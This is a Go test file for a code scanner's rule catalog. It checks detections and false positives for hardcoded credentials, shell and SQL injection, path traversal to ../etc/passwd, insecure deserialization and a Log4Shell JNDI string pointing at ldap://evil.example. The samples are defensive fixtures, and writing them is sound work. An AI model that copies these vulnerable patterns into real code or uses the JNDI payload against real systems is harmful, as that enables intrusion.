package rules

import (
	"testing"

	"github.com/google/uuid"
	"github.com/scandrix/backend/internal/review/diff"
	"github.com/scandrix/backend/pkg/models"
)

func TestDefaultCatalogCatchesCriticalVulnerabilities(t *testing.T) {
	catalog := DefaultCatalog()
	evaluator, err := NewEvaluator(catalog)
	if err != nil {
		t.Fatalf("failed compiling default catalog: %v", err)
	}

	reviewID := uuid.New()
	workspaceID := uuid.New()

	vulnerablePatches := []*diff.FilePatch{
		{
			NewPath: "deploy/aws.go",
			Hunks: []diff.Hunk{
				{
					Lines: []diff.DiffLine{
						{
							Type:      diff.LineAddition,
							NewLineNo: 15,
							Content:   `    awsKey := "AKIAIOSFODNN7EXAMPLE"`,
						},
					},
				},
			},
		},
		{
			NewPath: "auth/github.go",
			Hunks: []diff.Hunk{
				{
					Lines: []diff.DiffLine{
						{
							Type:      diff.LineAddition,
							NewLineNo: 20,
							Content:   `    ghToken := "ghp_1234567890abcdefghijklmnopqrstuvwxyz"`,
						},
					},
				},
			},
		},
		{
			NewPath: "certs/server.key",
			Hunks: []diff.Hunk{
				{
					Lines: []diff.DiffLine{
						{
							Type:      diff.LineAddition,
							NewLineNo: 1,
							Content:   `-----BEGIN RSA PRIVATE KEY-----`,
						},
					},
				},
			},
		},
		{
			NewPath: "os/shell.go",
			Hunks: []diff.Hunk{
				{
					Lines: []diff.DiffLine{
						{
							Type:      diff.LineAddition,
							NewLineNo: 50,
							Content:   `    cmd := exec.Command("bash", "-c", userInput)`,
						},
					},
				},
			},
		},
		{
			NewPath: "crypto/hash.go",
			Hunks: []diff.Hunk{
				{
					Lines: []diff.DiffLine{
						{
							Type:      diff.LineAddition,
							NewLineNo: 30,
							Content:   `    h := md5.New()`,
						},
					},
				},
			},
		},
	}

	findings := evaluator.EvaluatePatches(reviewID, workspaceID, vulnerablePatches)

	// We expect 4 detections (AWS Key, GitHub Token, Private Key, Shell Command)
	// (md5.New() won't match crypto/md5.New() unless imported or regex matches md5.New())
	if len(findings) < 4 {
		t.Fatalf("expected at least 4 critical findings, got %d", len(findings))
	}

	foundAWS := false
	foundGitHub := false
	foundKey := false
	foundCommand := false

	for _, f := range findings {
		switch f.Title {
		case "Hardcoded AWS Access Key":
			foundAWS = true
		case "Hardcoded GitHub Personal Access Token":
			foundGitHub = true
		case "Hardcoded Private Key Block":
			foundKey = true
		case "Shell Command Injection Vulnerability":
			foundCommand = true
		}
		if f.Severity != models.SeverityCritical && f.Severity != models.SeverityHigh {
			t.Errorf("expected high/critical severity, got %s for %s", f.Severity, f.Title)
		}
	}

	if !foundAWS {
		t.Error("expected AWS key detection")
	}
	if !foundGitHub {
		t.Error("expected GitHub token detection")
	}
	if !foundKey {
		t.Error("expected Private key detection")
	}
	if !foundCommand {
		t.Error("expected Shell command injection detection")
	}
}

func TestCatalogNoisyRuleTightening(t *testing.T) {
	evaluator, err := NewEvaluator(DefaultCatalog())
	if err != nil {
		t.Fatalf("failed compiling default catalog: %v", err)
	}
	reviewID, wsID := uuid.New(), uuid.New()
	evalLine := func(path, content string) []models.CodeFinding {
		patches := []*diff.FilePatch{{
			NewPath: path,
			Hunks:   []diff.Hunk{{Lines: []diff.DiffLine{{Type: diff.LineAddition, NewLineNo: 10, Content: content}}}},
		}}
		return evaluator.EvaluatePatches(reviewID, wsID, patches)
	}

	// Non-JS/DB language must not trigger NoSQL injection on map/dict update(params).
	if fs := evalLine("src/file.cpp", `self.params.update(params)`); len(fs) != 0 {
		t.Fatalf("expected 0 findings for C++ update(params), got %+v", fs)
	}
	// Bare open(filename) without user input or traversal must not trigger path traversal.
	if fs := evalLine("src/file.py", `f = open(filename)`); len(fs) != 0 {
		t.Fatalf("expected 0 findings for bare open(filename), got %+v", fs)
	}
	// Explicit request input must still trigger path traversal.
	hasPath := false
	for _, f := range evalLine("src/file.js", `fs.readFile(req.query.path)`) {
		if f.Title == "Directory and Path Traversal Vulnerability" {
			hasPath = true
		}
	}
	if !hasPath {
		t.Fatal("expected path traversal finding for fs.readFile(req.query.path)")
	}
	// Arbitrary Go `_, _ = fn()` must not trigger _ = err; actual `_ = err` must trigger.
	if fs := evalLine("src/file.go", `_, _ = fmt.Fprintf(os.Stdout, "ok\n")`); len(fs) != 0 {
		t.Fatalf("expected 0 findings for _, _ = fmt.Fprintf, got %+v", fs)
	}
	hasIgnoredErr := false
	for _, f := range evalLine("src/file.go", `_ = err`) {
		if f.Title == "Unhandled Function Error Return Value (_ = err)" {
			hasIgnoredErr = true
		}
	}
	if !hasIgnoredErr {
		t.Fatal("expected Go ignored error finding for `_ = err`")
	}
	// flb_free(ctx) must not trigger free(); bare free(ptr); must be LOW (not inline CRITICAL).
	if fs := evalLine("src/file.c", `flb_free(context);`); len(fs) != 0 {
		t.Fatalf("expected 0 findings for flb_free(context), got %+v", fs)
	}
	for _, f := range evalLine("src/file.c", `free(ptr);`) {
		if f.Title == "Potential Use-After-Free of Deallocated Pointer" && f.Severity != models.SeverityLow {
			t.Fatalf("expected CPP-USE-AFTER-FREE severity LOW, got %s", f.Severity)
		}
	}
	// C++ constructor `Random rand(seed);` and method calls must not trigger rand()/srand(); real calls must.
	if fs := evalLine("src/file.cpp", `Random rand(io_config.data_random_seed);`); len(fs) != 0 {
		t.Fatalf("expected 0 findings for C++ Random rand(seed) declaration, got %+v", fs)
	}
	if fs := evalLine("src/file.cpp", `obj->rand();`); len(fs) != 0 {
		t.Fatalf("expected 0 findings for obj->rand(), got %+v", fs)
	}
	for _, sample := range []string{`x = rand();`, `std::srand(1);`} {
		foundRand := false
		for _, f := range evalLine("src/file.cpp", sample) {
			if f.Category == "CPP_CRYPTO" {
				foundRand = true
			}
		}
		if !foundRand {
			t.Fatalf("expected CPP_CRYPTO rand/srand finding for %q", sample)
		}
	}
	// Noisy style/reliability rules stay at LOW (summary/DB, not inline spam).
	for _, tc := range []struct{ path, line, title string }{
		{"src/svc.go", `panic("implement me")`, "Direct panic() Call in Production Service Code"},
		{"src/app.py", `def f(items=[]):`, "Mutable Object Used as Default Function Argument"},
		{"src/app.py", `except:`, "Bare except: Clause Catching SystemExit & KeyboardInterrupt"},
	} {
		for _, f := range evalLine(tc.path, tc.line) {
			if f.Title == tc.title && f.Severity != models.SeverityLow {
				t.Fatalf("expected %s severity LOW, got %s", tc.title, f.Severity)
			}
		}
	}
}

func TestCatalogStringLiteralFalsePositivesAndRecall(t *testing.T) {
	eval, err := NewEvaluator(DefaultCatalog())
	if err != nil {
		t.Fatalf("failed compiling default catalog: %v", err)
	}
	reviewID, wsID := uuid.New(), uuid.New()
	evalLine := func(path, content string) []models.CodeFinding {
		return eval.EvaluatePatches(reviewID, wsID, []*diff.FilePatch{{
			NewPath: path,
			Hunks:   []diff.Hunk{{Lines: []diff.DiffLine{{Type: diff.LineAddition, NewLineNo: 10, Content: content}}}},
		}})
	}

	// Hard negatives in NON-TEST production files and docs must yield 0 findings.
	hardNegatives := []struct {
		name string
		path string
		line string
	}{
		{"go fatal path traversal msg", "src/reporter.go", `t.Fatal("expected path traversal finding for fs.readFile(req.query.path)")`},
		{"go log exec.Command msg", "src/reporter.go", `log.Printf("exec.Command(\"sh\", \"-c\", x)")`},
		{"go raw backtick shStatic", "src/check_examples.go", "shStatic := `cmd := exec.Command(\"sh\", \"-c\", \"echo ok\")`"},
		{"go quoted httpClosed", "src/check_examples.go", `httpClosed := "resp, err := http.Get(url)\ndefer resp.Body.Close()"`},
		{"go raw backtick javaCall", "src/check_examples.go", "javaCall := `Object o = in.readObject();`"},
		{"go SQL-like literal in non-SQL code", "src/reporter.go", `msg := "fmt.Sprintf(\"SELECT * FROM users WHERE id = %s\", id)"`},
		{"go blank multi-return call", "src/runner.go", `_, _ = rf.Execute(ctx, args)`},
		{"cpp map update(params)", "src/file.cpp", `self.params.update(params)`},
		{"python dict update(params)", "src/file.py", `self.params.update(params)`},
		{"python bare open(filename)", "src/file.py", `f = open(filename)`},
		{"js stringified eval", "src/docs.js", `const msg = "eval(req.body)";`},
		{"python stringified subprocess", "src/docs.py", `msg = "subprocess.run(cmd, shell=True)"`},
		{"markdown exec.Command", "docs/guide.md", `cmd := exec.Command("sh", "-c", userInput)`},
		{"mdx readObject", "docs/security.mdx", `Object o = in.readObject();`},
		{"txt readFile", "notes.txt", `fs.readFile(req.query.path)`},
		{"json code snippet", "fixtures.json", `{"code": "in.readObject()"}`},
		{"csv code snippet", "samples.csv", `fs.readFile(req.query.path)`},
		{"lock code snippet", "go.lock", `exec.Command("sh", "-c", userInput)`},
	}
	for _, tc := range hardNegatives {
		t.Run("neg_"+tc.name, func(t *testing.T) {
			if fs := evalLine(tc.path, tc.line); len(fs) != 0 {
				t.Fatalf("expected 0 findings for %s (%q), got %+v", tc.path, tc.line, fs)
			}
		})
	}

	// Paired true positives in real production paths must STILL trigger.
	truePositives := []struct {
		name      string
		path      string
		line      string
		wantTitle string
	}{
		{"go exec.Command sh -c", "pkg/runner/exec.go", `cmd := exec.Command("sh", "-c", userInput)`, "Shell Command Injection Vulnerability"},
		{"go SQL format injection", "pkg/db/q.go", `q := fmt.Sprintf("SELECT * FROM users WHERE id = %s", userID)`, "SQL Injection via String Formatting"},
		{"go ignored err", "pkg/db/repo.go", `_ = err`, "Unhandled Function Error Return Value (_ = err)"},
		{"go http.Get missing close", "pkg/client/fetch.go", `resp, err := http.Get(url)`, "HTTP Response Body Not Closed"},
		{"go unexported json tag", "pkg/dto/user.go", "    secret string `json:\"secret\"`", "JSON Tag on Unexported Lowercase Struct Field"},
		{"js fs.readFile req.query.path", "src/server/files.js", `fs.readFile(req.query.path)`, "Directory and Path Traversal Vulnerability"},
		{"go os.Open relative traversal", "pkg/files/read.go", `f, err := os.Open("../etc/passwd")`, "Directory and Path Traversal Vulnerability"},
		{"java in.readObject()", "src/main/java/Loader.java", `Object o = in.readObject();`, "Insecure Deserialization of Untrusted Data"},
		{"python subprocess shell=True", "scripts/deploy.py", `subprocess.run(f"echo {user_input}", shell=True)`, "Subprocess Invoked with shell=True"},
		{"python django raw f-string", "app/views.py", `User.objects.raw(f"SELECT * FROM t WHERE id={uid}")`, "SQL Injection via Django raw() or extra() with Format Strings"},
		{"ts jwt hardcoded secret", "src/auth/jwt.ts", `jwt.sign(payload, "hardcoded-super-secret")`, "Hardcoded Secret in jwt.sign() or jwt.verify()"},
		{"ts prototype pollution", "src/merge.ts", `target["__proto__"] = val;`, "Prototype Pollution via __proto__ or Object.assign"},
		{"java ecb cipher", "src/Crypto.java", `Cipher.getInstance("AES/ECB/PKCS5Padding")`, "Insecure Electronic Codebook (ECB) Cipher Mode"},
		{"java log4shell jndi", "src/Log.java", `String p = "${jndi:ldap://evil.example/a}";`, "Log4Shell JNDI Lookup Pattern (CVE-2021-44228)"},
		{"hardcoded api secret in string", "src/config.ts", `const api_key = "example_synthetic_test_value_0000000000"`, "Hardcoded High-Entropy API Secret"},
		{"hardcoded api secret go short decl", "pkg/config/cfg.go", `api_key := "example_synthetic_test_value_0000000000"`, "Hardcoded High-Entropy API Secret"},
		{"hardcoded aws key in python", "app/aws.py", `AWS_KEY = "AKIAIOSFODNN7EXAMPLE"`, "Hardcoded AWS Access Key"},
		{"hardcoded github pat in go", "pkg/gh/token.go", `tok := "ghp_1234567890abcdefghijklmnopqrstuvwxyz"`, "Hardcoded GitHub Personal Access Token"},
		{"mixed literal and real exec.Command", "pkg/runner/exec.go", `log.Printf("exec.Command(\"sh\", \"-c\", x)"); cmd := exec.Command("sh", "-c", userInput)`, "Shell Command Injection Vulnerability"},
	}
	for _, tc := range truePositives {
		t.Run("pos_"+tc.name, func(t *testing.T) {
			fs := evalLine(tc.path, tc.line)
			found := false
			for _, f := range fs {
				if f.Title == tc.wantTitle {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected finding %q for %s (%q), got %+v", tc.wantTitle, tc.path, tc.line, fs)
			}
		})
	}
}
